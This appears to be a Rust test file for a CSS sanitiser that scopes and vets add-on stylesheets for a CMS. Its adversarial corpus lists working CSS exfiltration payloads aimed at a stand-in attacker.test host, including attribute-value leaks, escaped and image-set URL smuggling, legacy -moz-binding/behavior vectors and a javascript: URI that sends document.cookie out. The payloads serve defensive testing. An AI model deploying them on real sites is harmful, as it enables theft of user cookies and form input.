use super::*;

mod calc_sums;
mod containment;

fn ctx() -> ScanContext {
    ScanContext {
        scope_selector: ".sakka-slot-card".into(),
        addon_id: "test-addon".into(),
    }
}

#[test]
fn parses_and_serializes_valid_css() {
    let r = scan(".chrome { color: red; padding: 4px; }", &ctx());
    assert!(
        !r.rejected,
        "valid CSS must not be rejected: {:?}",
        r.findings
    );
    let css = r.scoped_css.expect("scoped css present on success");
    assert!(css.contains("color"), "declarations retained: {css}");
}

#[test]
fn belt_and_suspenders_catches_raw_import() {
    // Direct unit check of the final sweep, independent of the typed pass.
    assert_eq!(
        belt_and_suspenders("@import url('evil.css');").map(|f| f.rule),
        Some("no-import"),
    );
    assert!(belt_and_suspenders(".ok { color: red }").is_none());
}

// ── Security reject corpus ─────────────────────────────────────────────────

/// Reject rule ids that fired on a scan.
fn reject_rules(r: &ScanResult) -> Vec<&str> {
    r.findings
        .iter()
        .filter(|f| f.severity == Severity::Reject)
        .map(|f| f.rule)
        .collect()
}

#[test]
fn rejects_import() {
    let r = scan("@import url('https://evil.example/x.css');", &ctx());
    assert!(r.rejected, "{:?}", r.findings);
    assert!(reject_rules(&r).contains(&"no-import"), "{:?}", r.findings);
    assert!(r.scoped_css.is_none(), "rejected scans emit no css");
}

#[test]
fn rejects_external_url_in_background() {
    let r = scan(
        ".a { background: url('https://evil.example/x.png'); }",
        &ctx(),
    );
    assert!(
        reject_rules(&r).contains(&"external-url"),
        "{:?}",
        r.findings
    );
}

#[test]
fn rejects_external_url_in_cursor() {
    let r = scan(
        ".a { cursor: url('https://evil.example/x.cur'), auto; }",
        &ctx(),
    );
    assert!(
        reject_rules(&r).contains(&"external-url"),
        "{:?}",
        r.findings
    );
}

#[test]
fn rejects_protocol_relative_url() {
    let r = scan(".a { background: url('//evil.example/x.png'); }", &ctx());
    assert!(
        reject_rules(&r).contains(&"external-url"),
        "{:?}",
        r.findings
    );
}

#[test]
fn rejects_font_face() {
    let r = scan(
        "@font-face { font-family: x; src: url('y.woff2'); }",
        &ctx(),
    );
    assert!(
        reject_rules(&r).contains(&"no-font-face"),
        "{:?}",
        r.findings
    );
}

#[test]
fn rejects_javascript_uri_in_url() {
    let r = scan(".a { background: url('javascript:alert(1)'); }", &ctx());
    assert!(r.rejected, "{:?}", r.findings);
}

#[test]
fn rejects_external_url_nested_in_media() {
    // Proves the visitor descends into nested at-rules.
    let r = scan(
        "@media (min-width: 100px) { .a { background: url('http://x/y.png'); } }",
        &ctx(),
    );
    assert!(
        reject_rules(&r).contains(&"external-url"),
        "nested descent: {:?}",
        r.findings
    );
}

#[test]
fn expression_never_reaches_output() {
    // `expression()` is invalid modern CSS. Whether lightningcss drops it
    // during parsing or keeps it as an unparsed value, it must never reach
    // the browser — either rejected, or stripped from the output.
    let r = scan(".a { width: expression(alert(1)); }", &ctx());
    let out = r.scoped_css.clone().unwrap_or_default();
    assert!(
        r.rejected || !out.to_ascii_lowercase().contains("expression("),
        "expression leaked: out={out:?} findings={:?}",
        r.findings,
    );
}

// ── Allow corpus (safe CSS must pass) ──────────────────────────────────────

#[test]
fn allows_relative_url() {
    let r = scan(".a { background: url('textures/grain.png'); }", &ctx());
    assert!(!r.rejected, "relative url allowed: {:?}", r.findings);
}

#[test]
fn allows_data_uri() {
    let r = scan(
        ".a { background: url('data:image/png;base64,iVBORw0KGgoAAAANS'); }",
        &ctx(),
    );
    assert!(!r.rejected, "data uri allowed: {:?}", r.findings);
}

#[test]
fn allows_safe_visual_css() {
    // A terminal-flavoured effect built only from safe primitives.
    let css = r#"
        .chrome::before { content: "$ "; color: #00ff66; }
        .chrome { border: 1px solid #00ff66; padding: 8px; background: linear-gradient(#001, #010); }
        @keyframes blink { 50% { opacity: 0; } }
        .cursor { animation: blink 1s steps(1) infinite; }
    "#;
    let r = scan(css, &ctx());
    assert!(!r.rejected, "safe css must pass: {:?}", r.findings);
    assert!(r.scoped_css.is_some());
}

#[test]
fn is_external_url_classifies_correctly() {
    assert!(is_external_url("https://x/y.png"));
    assert!(is_external_url("http://x/y.png"));
    assert!(is_external_url("//x/y.png"));
    assert!(is_external_url("javascript:alert(1)"));
    assert!(is_external_url("file:///etc/passwd"));
    assert!(!is_external_url("textures/grain.png"));
    assert!(!is_external_url("./x.png"));
    assert!(!is_external_url("../assets/x.png"));
    assert!(!is_external_url("data:image/png;base64,AAAA"));
    assert!(!is_external_url("x.png?v=2#frag"));
}

// ── Scoping ────────────────────────────────────────────────────────────────

#[test]
fn scopes_selector_under_slot() {
    let r = scan(".frame { border: 1px solid red; }", &ctx());
    assert!(!r.rejected, "{:?}", r.findings);
    let css = r.scoped_css.unwrap();
    assert!(
        css.contains(".sakka-slot-card"),
        "scope container present: {css}"
    );
    assert!(css.contains(".frame"), "authored selector retained: {css}");
    // Nothing is emitted as a top-level `.frame` rule — the slot is the root.
    assert!(
        css.trim_start().starts_with(".sakka-slot-card"),
        "output must be rooted at the slot, not the authored selector: {css}",
    );
}

#[test]
fn scope_escape_selectors_become_inert() {
    // `:root` / `html` / `body` can't be descendants of the slot, so once
    // bound under it they match nothing — the escape is neutralised.
    let r = scan("body { background: red; } :root { --x: 1; }", &ctx());
    assert!(!r.rejected, "{:?}", r.findings);
    let css = r.scoped_css.unwrap();
    assert!(
        css.trim_start().starts_with(".sakka-slot-card"),
        "rooted at slot: {css}"
    );
}

#[test]
fn keyframes_lifted_to_top_level() {
    let r = scan(
        ".cursor { animation: pulse 1s infinite; } @keyframes pulse { 50% { opacity: 0; } }",
        &ctx(),
    );
    assert!(!r.rejected, "{:?}", r.findings);
    let css = r.scoped_css.unwrap();
    assert!(
        css.contains("@keyframes"),
        "keyframes preserved at top level: {css}"
    );
    assert!(
        css.contains(".sakka-slot-card"),
        "animation rule is scoped: {css}"
    );
}

#[test]
fn keyframes_namespaced_to_addon() {
    // ctx().addon_id == "test-addon" → prefix "test-addon-".
    let r = scan(
        ".cursor { animation: blink 1s infinite; } @keyframes blink { 50% { opacity: 0; } }",
        &ctx(),
    );
    assert!(!r.rejected, "{:?}", r.findings);
    let css = r.scoped_css.unwrap();
    // The original bare name must be gone, replaced everywhere by the
    // namespaced form — definition AND reference.
    assert!(
        css.contains("test-addon-blink"),
        "namespaced name present: {css}"
    );
    assert!(
        css.matches("blink").count() == css.matches("test-addon-blink").count(),
        "every `blink` (definition + animation reference) must be namespaced: {css}",
    );
}

#[test]
fn unrelated_animation_reference_is_left_alone() {
    // An addon that references a keyframes it does NOT define (e.g. one from
    // the theme) must keep that reference intact.
    let r = scan(".x { animation: theme-spin 2s linear infinite; }", &ctx());
    assert!(!r.rejected, "{:?}", r.findings);
    let css = r.scoped_css.unwrap();
    assert!(
        css.contains("theme-spin"),
        "external reference preserved: {css}"
    );
    assert!(
        !css.contains("test-addon-theme-spin"),
        "must not namespace external ref: {css}"
    );
}

#[test]
fn scopes_rules_nested_in_media() {
    let r = scan("@media (min-width: 10px) { .a { color: red; } }", &ctx());
    assert!(!r.rejected, "{:?}", r.findings);
    let css = r.scoped_css.unwrap();
    assert!(css.contains("@media"), "media query retained: {css}");
    assert!(
        css.contains(".sakka-slot-card"),
        "rule inside media is scoped: {css}"
    );
}

// ── Adversarial corpus — real attack techniques MUST be blocked ─────────────

/// Each entry is a real exfiltration / RCE / breakout technique. Every one
/// must be rejected. Collects all leaks so a single run reveals every hole.
#[test]
fn adversarial_attacks_are_rejected() {
    let attacks: &[(&str, &str)] = &[
        // Remote-stylesheet load + blind exfiltration.
        ("import-url", "@import url('//attacker.test/log');"),
        ("import-string", "@import 'https://attacker.test/x.css';"),
        ("import-uppercase", "@IMPORT url('//attacker.test/x');"),
        // Attribute-value exfiltration: leak a form field char by char.
        (
            "attr-value-exfil",
            "input[value^='a'] { background: url('https://attacker.test/a'); }",
        ),
        // Font-range text exfiltration.
        (
            "font-exfil",
            "@font-face { font-family: spy; src: url('https://attacker.test/f.woff2'); }",
        ),
        // CSS escape sequence hiding the scheme — the typed parser must decode
        // it (`\68\74\74\70` = "http"); a naive regex would miss this.
        (
            "escaped-scheme",
            r".x { background: url('\68\74\74\70://attacker.test/x'); }",
        ),
        // Whitespace obfuscation inside url().
        (
            "url-whitespace",
            ".x { background: url(   https://attacker.test/x   ); }",
        ),
        // Case obfuscation of the function + scheme.
        (
            "mixedcase-url",
            ".x { background: URL('HTTPS://attacker.test/x'); }",
        ),
        // Legacy RCE vectors (unparsed/unknown properties carrying a url).
        (
            "moz-binding-rce",
            ".x { -moz-binding: url('https://attacker.test/x.xml'); }",
        ),
        (
            "ie-behavior-rce",
            ".x { behavior: url('https://attacker.test/x.htc'); }",
        ),
        (
            "ie-expression",
            ".x { width: expression(alert(document.cookie)); }",
        ),
        // javascript: URI carrying an exfil payload.
        (
            "js-uri-cookie",
            r#".x { background: url('javascript:fetch("//a.test/"+document.cookie)'); }"#,
        ),
        // External url in every other url-bearing property.
        (
            "cursor-url",
            ".x { cursor: url('https://attacker.test/c.cur'), auto; }",
        ),
        (
            "mask-url",
            ".x { mask-image: url('https://attacker.test/m.svg'); }",
        ),
        (
            "border-image-url",
            ".x { border-image-source: url('https://attacker.test/b.png'); }",
        ),
        (
            "list-style-url",
            ".x { list-style-image: url('https://attacker.test/l.png'); }",
        ),
        // Quoted scheme (belt-and-suspenders must be quote-insensitive).
        (
            "quoted-http-bg",
            r#".x { background-image: url("http://attacker.test/x.png"); }"#,
        ),
        // image-set() smuggles an external url past the derived visitor:
        // lightningcss marks the option image `#[skip_type]`, so the auto-walk
        // never descends into it. Covers url(), bare-string, -webkit-, and the
        // attribute-value exfiltration this re-enables, plus mask-image.
        (
            "image-set-url",
            r#".x { background-image: image-set(url("https://attacker.test/x.png") 1x); }"#,
        ),
        (
            "image-set-bare",
            r#".x { background-image: image-set("https://attacker.test/x.png" 1x); }"#,
        ),
        (
            "webkit-image-set",
            r#".x { background-image: -webkit-image-set(url("https://attacker.test/x.png") 1x); }"#,
        ),
        (
            "image-set-attr",
            r#"input[value^="a"] { background-image: image-set(url("https://attacker.test/a") 1x); }"#,
        ),
        (
            "mask-image-set",
            r#".x { mask-image: image-set(url("https://attacker.test/m.svg") 1x); }"#,
        ),
    ];
    let mut not_rejected = Vec::new();
    for (name, css) in attacks {
        let r = scan(css, &ctx());
        // A real attack must be *actively rejected* — not silently stripped.
        // First, never let anything dangerous leak into the output:
        let emitted = r
            .scoped_css
            .clone()
            .unwrap_or_default()
            .to_ascii_lowercase();
        let leaked = (emitted.contains("://") && !emitted.contains("data:"))
            || emitted.contains("javascript:")
            || emitted.contains("expression(")
            || emitted.contains("@import")
            || emitted.contains("@font-face");
        assert!(
            !leaked,
            "[{name}] DANGER LEAKED to output: {:?}",
            r.scoped_css
        );
        // Second, it should be rejected with a finding, not quietly dropped:
        if !r.rejected {
            not_rejected.push(format!("[{name}]: {css} → findings={:?}", r.findings));
        }
    }
    assert!(
        not_rejected.is_empty(),
        "\n=== ATTACKS NOT ACTIVELY REJECTED (danger didn't leak, but no finding) ===\n{}\n",
        not_rejected.join("\n"),
    );
}

/// Safe-but-hostile selectors (aimed at CMS chrome) aren't rejected, but
/// scoping must bind them under the slot so they can't touch the real CMS.
#[test]
fn adversarial_containment_neutralises_cms_reach() {
    for css in [
        ".admin-bar { display: none; }",
        "html { filter: invert(1); }",
        "body * { visibility: hidden; }",
        ".sakka-editor, .kanri-toolbar { pointer-events: none; }",
    ] {
        let r = scan(css, &ctx());
        assert!(
            !r.rejected,
            "safe css unexpectedly rejected: {css} → {:?}",
            r.findings
        );
        let out = r.scoped_css.unwrap();
        assert!(
            out.trim_start().starts_with(".sakka-slot-card"),
            "escaped the slot: {css} → {out}",
        );
    }
}

// ── Perf budget: volume cap ────────────────────────────────────────────────

#[test]
fn rejects_oversized_stylesheet() {
    let css: String = (0..MAX_SELECTORS + 50)
        .map(|i| format!(".s{i} {{ color: red; }}\n"))
        .collect();
    let r = scan(&css, &ctx());
    assert!(r.rejected, "oversized must be rejected");
    assert!(reject_rules(&r).contains(&"volume-cap"), "{:?}", r.findings);
}

#[test]
fn rejects_declaration_flood() {
    // A handful of selectors, but a flood of declarations.
    let decls: String = (0..MAX_DECLARATIONS + 50)
        .map(|i| format!("--v{i}: {i};"))
        .collect();
    let css = format!(".a {{ {decls} }}");
    let r = scan(&css, &ctx());
    assert!(r.rejected, "declaration flood must be rejected");
    assert!(reject_rules(&r).contains(&"volume-cap"), "{:?}", r.findings);
}

#[test]
fn allows_normal_sized_stylesheet() {
    let css: String = (0..25)
        .map(|i| format!(".s{i} {{ color: red; padding: 1px; }}\n"))
        .collect();
    let r = scan(&css, &ctx());
    assert!(!r.rejected, "normal size must pass: {:?}", r.findings);
}

// ── Perf budget: advisory warnings ─────────────────────────────────────────

fn warn_rules(r: &ScanResult) -> Vec<&str> {
    r.findings
        .iter()
        .filter(|f| f.severity == Severity::Warn)
        .map(|f| f.rule)
        .collect()
}

#[test]
fn warns_on_layout_triggering_animation() {
    let r = scan(
        ".a { animation: grow 1s; } @keyframes grow { from { width: 0; } to { width: 100px; } }",
        &ctx(),
    );
    assert!(
        !r.rejected,
        "warnings must not block serving: {:?}",
        r.findings
    );
    assert!(
        warn_rules(&r).contains(&"layout-animation"),
        "{:?}",
        r.findings
    );
    assert!(
        r.scoped_css.is_some(),
        "a warned scan still emits scoped css"
    );
}

#[test]
fn no_warn_on_compositor_animation() {
    let r = scan(
        ".a { animation: fade 1s; } @keyframes fade { to { opacity: 0; transform: scale(2); } }",
        &ctx(),
    );
    assert!(
        !warn_rules(&r).contains(&"layout-animation"),
        "transform/opacity animation must not warn: {:?}",
        r.findings,
    );
}

#[test]
fn warns_on_will_change() {
    let r = scan(".a { will-change: transform; }", &ctx());
    assert!(!r.rejected, "{:?}", r.findings);
    assert!(warn_rules(&r).contains(&"will-change"), "{:?}", r.findings);
}

#[test]
fn warns_on_backdrop_filter() {
    let r = scan(".glass { backdrop-filter: blur(10px); }", &ctx());
    assert!(warn_rules(&r).contains(&"heavy-filter"), "{:?}", r.findings);
}

#[test]
fn warns_on_filter_blur() {
    let r = scan(".x { filter: blur(4px); }", &ctx());
    assert!(!r.rejected, "{:?}", r.findings);
    assert!(
        warn_rules(&r).contains(&"heavy-filter"),
        "filter: blur() must warn: {:?}",
        r.findings
    );
}

#[test]
fn warns_on_filter_drop_shadow() {
    let r = scan(".x { filter: drop-shadow(0 2px 4px black); }", &ctx());
    assert!(warn_rules(&r).contains(&"heavy-filter"), "{:?}", r.findings);
}

#[test]
fn no_warn_on_cheap_filter() {
    // Colour-adjust filters are cheap and must not raise the heavy-filter flag.
    let r = scan(".x { filter: brightness(1.2) contrast(0.9); }", &ctx());
    assert!(
        !warn_rules(&r).contains(&"heavy-filter"),
        "cheap filters must not warn: {:?}",
        r.findings,
    );
}

#[test]
fn warns_on_many_box_shadows() {
    let r = scan(
        ".x { box-shadow: 0 0 1px red, 0 0 2px blue, 0 0 3px green; }",
        &ctx(),
    );
    assert!(!r.rejected, "{:?}", r.findings);
    assert!(
        warn_rules(&r).contains(&"many-shadows"),
        "3 stacked shadows must warn: {:?}",
        r.findings
    );
}

#[test]
fn no_warn_on_single_box_shadow() {
    // The Card Lift built-in's pattern — a single modest shadow stays silent.
    let r = scan(".x { box-shadow: 0 8px 24px rgba(0, 0, 0, .12); }", &ctx());
    assert!(
        !warn_rules(&r).contains(&"many-shadows"),
        "a single box-shadow must not warn: {:?}",
        r.findings,
    );
}

// ── Clickjacking: fixed / sticky positioning ───────────────────────────────

#[test]
fn rejects_fixed_position() {
    let r = scan(
        ".overlay { position: fixed; inset: 0; z-index: 9999; }",
        &ctx(),
    );
    assert!(r.rejected, "{:?}", r.findings);
    assert!(
        reject_rules(&r).contains(&"fixed-position"),
        "{:?}",
        r.findings
    );
}

#[test]
fn rejects_sticky_position() {
    let r = scan(".bar { position: sticky; top: 0; }", &ctx());
    assert!(
        reject_rules(&r).contains(&"fixed-position"),
        "{:?}",
        r.findings
    );
}

#[test]
fn allows_absolute_position() {
    // Absolute is fine — it positions relative to the (scoped) slot, not the
    // viewport, so it cannot escape the slot's bounds.
    let r = scan(".layer { position: absolute; inset: 0; }", &ctx());
    assert!(!r.rejected, "absolute must pass: {:?}", r.findings);
}

// ── Dogfood: terminal's signature effects pass, a malicious variant rejects ─

#[test]
fn dogfood_terminal_effects_pass_clean() {
    // Window chrome, CRT scanlines, and a blink cursor — terminal's four
    // signature gestures, built only from safe primitives (content strings,
    // borders, gradients, absolute positioning, transform/opacity animation).
    let chrome = r#"
        .frame { border: 1px solid #00ff66; border-radius: 6px; background: #001100; }
        .frame::before {
            content: "\25CF \25CF \25CF";
            display: block; padding: 4px 8px; color: #00ff66;
            letter-spacing: 4px; border-bottom: 1px solid #00351f;
        }
    "#;
    let scanlines = r#"
        .page::after {
            content: ""; position: absolute; inset: 0; pointer-events: none;
            background: repeating-linear-gradient(transparent 0 2px, rgba(0,0,0,.25) 2px 4px);
            mix-blend-mode: multiply;
        }
    "#;
    let cursor = r#"
        .prompt::after { content: "\2588"; animation: blink 1s steps(1) infinite; }
        @keyframes blink { 50% { opacity: 0; } }
    "#;
    for (name, css) in [
        ("chrome", chrome),
        ("scanlines", scanlines),
        ("cursor", cursor),
    ] {
        let r = scan(css, &ctx());
        assert!(
            !r.rejected,
            "terminal {name} effect must pass clean: {:?}",
            r.findings
        );
        let out = r.scoped_css.expect("scoped css emitted");
        assert!(
            out.contains(".sakka-slot-card"),
            "{name} must be scoped: {out}"
        );
    }
}

#[test]
fn dogfood_malicious_terminal_variant_rejects() {
    // The same chrome, but the title-bar "logo" is sneakily loaded from an
    // attacker host — it would beacon on every page view. Must reject.
    let evil = r#"
        .frame::before {
            content: "\25CF \25CF \25CF";
            background: url('https://attacker.test/beacon.png');
        }
    "#;
    let r = scan(evil, &ctx());
    assert!(
        r.rejected,
        "malicious terminal variant must reject: {:?}",
        r.findings
    );
    assert!(
        reject_rules(&r).contains(&"external-url"),
        "{:?}",
        r.findings
    );
}

// ── image-set() external-url exfiltration ───────────────────────────────────

#[test]
fn image_set_external_url_is_rejected() {
    // lightningcss marks `ImageSetOption::image` `#[skip_type]`, so the derived
    // visitor's auto-walk early-returns and never runs `visit_url` on the url
    // inside `image-set()`. Without a manual walk the external url reaches the
    // browser, re-enabling char-by-char attribute-value exfiltration that the
    // plain-`url()` ban otherwise blocks. Every form must reject with
    // `external-url` and nothing may leak to the output.
    let rejects: &[(&str, &str)] = &[
        (
            "url-form",
            r#"& { background-image: image-set(url("https://attacker.test/beacon.png") 1x); }"#,
        ),
        (
            "bare-string",
            r#"& { background-image: image-set("https://attacker.test/beacon.png" 1x); }"#,
        ),
        (
            "webkit",
            r#"& { background-image: -webkit-image-set(url("https://attacker.test/x") 1x); }"#,
        ),
        (
            "attr-exfil",
            r#"input[value^="a"] { background-image: image-set(url("https://attacker.test/a") 1x); }"#,
        ),
        (
            "mask-image",
            r#"& { mask-image: image-set(url("https://attacker.test/m") 1x); }"#,
        ),
    ];
    for (name, css) in rejects {
        let r = scan(css, &ctx());
        let emitted = r
            .scoped_css
            .clone()
            .unwrap_or_default()
            .to_ascii_lowercase();
        assert!(
            !emitted.contains("://") || emitted.contains("data:"),
            "[{name}] external url leaked to output: {:?}",
            r.scoped_css,
        );
        assert!(
            r.rejected,
            "[{name}] image-set exfil must reject: {css} → {:?}",
            r.findings
        );
        assert!(
            reject_rules(&r).contains(&"external-url"),
            "[{name}] {:?}",
            r.findings
        );
    }
}

#[test]
fn image_set_data_uri_and_plain_css_pass() {
    // Positive controls: a self-contained data: URI inside image-set() is safe,
    // and a trivially-safe sheet stays clean — the manual walk must not
    // over-reject.
    let ok = scan(
        r#"& { background-image: image-set(url("data:image/png;base64,AAAA") 1x); }"#,
        &ctx(),
    );
    assert!(!ok.rejected, "data: image-set must pass: {:?}", ok.findings);
    let plain = scan("& { color: red; }", &ctx());
    assert!(
        !plain.rejected,
        "plain color must pass: {:?}",
        plain.findings
    );
}

// ── Sibling-combinator scope escape ─────────────────────────────────────────

#[test]
fn rejects_sibling_combinator_scope_escape() {
    // After scope-wrapping (`.slot { <authored> }`), a top-level `& ~ x` /
    // `& + x` resolves to `.slot ~ x` — a SIBLING of the slot container, which
    // matches other cards and page chrome OUTSIDE the slot. A compound anchor
    // (`&.foo ~ x`) escapes the same way.
    for (name, css) in [
        ("later-sibling", "& ~ .sakka-card { display: none }"),
        ("next-sibling", "& + .sakka-site-header { opacity: 0 }"),
        ("compound-anchor", "&.foo ~ .sakka-card { display: none }"),
    ] {
        let r = scan(css, &ctx());
        assert!(
            r.rejected,
            "[{name}] sibling escape must reject: {css} → {:?}",
            r.findings
        );
        assert!(
            reject_rules(&r).contains(&"selector-escape"),
            "[{name}] {:?}",
            r.findings
        );
    }
}

#[test]
fn allows_descendant_and_child_nesting() {
    // Descendant/child nesting is contained under the slot and must stay allowed.
    for (name, css) in [
        ("descendant", "& .inner { color: red }"),
        ("child", "& > .child { color: red }"),
    ] {
        let r = scan(css, &ctx());
        assert!(
            !r.rejected,
            "[{name}] contained nesting must pass: {css} → {:?}",
            r.findings
        );
        let out = r.scoped_css.unwrap();
        assert!(out.contains(".sakka-slot-card"), "[{name}] scoped: {out}");
    }
}

#[test]
fn rejects_sibling_escape_via_group_rules_and_pseudos() {
    // A leading-`&` sibling combinator also escapes when wrapped in a
    // conditional group rule (`&` still binds to `.slot` there) or hidden in a
    // logical pseudo-class (`:is(& ~ .x)` → `:is(.slot ~ .x)`). All must reject.
    for (name, css) in [
        (
            "media-nested",
            "@media (min-width:1px) { & ~ .sakka-card { display:none } }",
        ),
        (
            "supports-nested",
            "@supports (display:grid) { & ~ .sakka-card { display:none } }",
        ),
        (
            "layer-nested",
            "@layer x { & ~ .sakka-card { display:none } }",
        ),
        (
            "media-in-supports",
            "@supports (display:grid) { @media (min-width:1px) { & + .sakka-card { opacity:0 } } }",
        ),
        ("is-wrapped", ":is(& ~ .sakka-card) { display:none }"),
        ("where-wrapped", ":where(& ~ .sakka-card) { display:none }"),
        ("not-wrapped", ":not(& ~ .sakka-card) { display:none }"),
        ("is-compound", ".foo:is(& ~ .sakka-card) { display:none }"),
    ] {
        let r = scan(css, &ctx());
        assert!(
            r.rejected,
            "[{name}] escape must reject: {css} → {:?}",
            r.findings
        );
        assert!(
            reject_rules(&r).contains(&"selector-escape"),
            "[{name}] {:?}",
            r.findings
        );
    }
}

#[test]
fn allows_contained_group_rule_and_pseudo_nesting() {
    // Positive controls — the group-rule / pseudo hardening must not reject
    // legitimate responsive self-styling or contained pseudo usage.
    for (name, css) in [
        ("media-self", "@media (min-width:1px) { & { color: red } }"),
        (
            "media-descendant",
            "@media (min-width:1px) { & .inner { color: red } }",
        ),
        ("not-simple", "&:not(.disabled) { color: red }"),
        ("is-descendant", "& :is(.a, .b) { color: red }"),
        ("sibling-after-descent", "& .a ~ .b { color: red }"),
    ] {
        let r = scan(css, &ctx());
        assert!(
            !r.rejected,
            "[{name}] contained CSS must pass: {css} → {:?}",
            r.findings
        );
    }
}

// ── String-named @keyframes escape namespacing ──────────────────────────────

#[test]
fn rejects_string_named_keyframes() {
    // `@keyframes "spin"` (KeyframesName::Custom) is document-global and can't be
    // namespaced per-addon — its string reference form isn't reachable through
    // the custom-ident rewrite path — so it collides with a theme's or another
    // addon's `spin`. Fail closed: reject the sheet; no bare global name may leak.
    let r = scan(r#"@keyframes "spin" { to { opacity: 0 } }"#, &ctx());
    assert!(
        r.rejected,
        "string-named keyframes must reject: {:?}",
        r.findings
    );
    assert!(
        reject_rules(&r).contains(&"string-keyframes"),
        "{:?}",
        r.findings
    );
    let out = r.scoped_css.clone().unwrap_or_default();
    assert!(
        !out.contains("spin"),
        "no bare global keyframe name may leak: {out}"
    );
}

#[test]
fn ident_named_keyframes_still_namespaced() {
    // Positive control: the ident form is namespaced exactly as before —
    // definition AND reference rewritten to `test-addon-spin`.
    let r = scan(
        ".cursor { animation: spin 1s infinite; } @keyframes spin { 50% { opacity: 0; } }",
        &ctx(),
    );
    assert!(!r.rejected, "{:?}", r.findings);
    let css = r.scoped_css.unwrap();
    assert!(
        css.contains("test-addon-spin"),
        "ident keyframe namespaced: {css}"
    );
    assert!(
        css.matches("spin").count() == css.matches("test-addon-spin").count(),
        "every `spin` (definition + reference) must be namespaced: {css}",
    );
}

#[test]
fn position_try_declarations_keep_security_checks() {
    for (css, expected_rule) in [
        (
            "@position-try --fallback { position: fixed; }",
            "fixed-position",
        ),
        (
            "@position-try --fallback { background: url(https://example.invalid/leak); }",
            "external-url",
        ),
        (
            "@position-try --fallback { background: image-set(\"https://example.invalid/leak\" 1x); }",
            "external-url",
        ),
    ] {
        let result = scan(css, &ctx());
        assert!(result.rejected, "must reject {css}: {:?}", result.findings);
        assert!(
            reject_rules(&result).contains(&expected_rule),
            "must trigger {expected_rule} for {css}: {:?}",
            result.findings
        );
        assert!(result.scoped_css.is_none());
    }
}

#[test]
fn text_pseudo_elements_preserve_selector_containment() {
    for pseudo in ["::highlight(mark)", "::search-text"] {
        let escaped = scan(&format!("& ~ .outside{pseudo} {{ color: red }}"), &ctx());
        assert!(escaped.rejected, "{pseudo}: {:?}", escaped.findings);
        assert!(escaped.scoped_css.is_none());

        let contained = scan(&format!(".inside{pseudo} {{ color: red }}"), &ctx());
        assert!(!contained.rejected, "{pseudo}: {:?}", contained.findings);
        let css = contained.scoped_css.unwrap();
        assert!(css.contains(&ctx().scope_selector), "{css}");
        assert!(css.contains(pseudo), "{css}");
    }
}

#[test]
fn rejects_backslash_urls_that_browsers_resolve_to_external_hosts() {
    // CSS decodes each escaped backslash to one literal backslash. HTTP(S)
    // URL parsing treats that backslash as a slash, turning these into //host.
    for target in [r"/\\attacker.test/pixel", r"\\\\attacker.test/pixel"] {
        let css = format!(r#".x {{ background-image: url("{target}"); }}"#);
        let result = scan(&css, &ctx());
        assert!(result.rejected, "must reject {css}: {:?}", result.findings);
        assert!(reject_rules(&result).contains(&"external-url"));
        assert!(result.scoped_css.is_none());
    }
}

#[test]
fn preserves_ordinary_site_relative_image_urls() {
    for target in [
        "/media/photo.png",
        "assets/photo.png",
        "../assets/photo.png",
    ] {
        let css = format!(r#".x {{ background-image: url("{target}"); }}"#);
        let result = scan(&css, &ctx());
        assert!(!result.rejected, "{css}: {:?}", result.findings);
        assert!(result.scoped_css.unwrap().contains(target));
    }
}
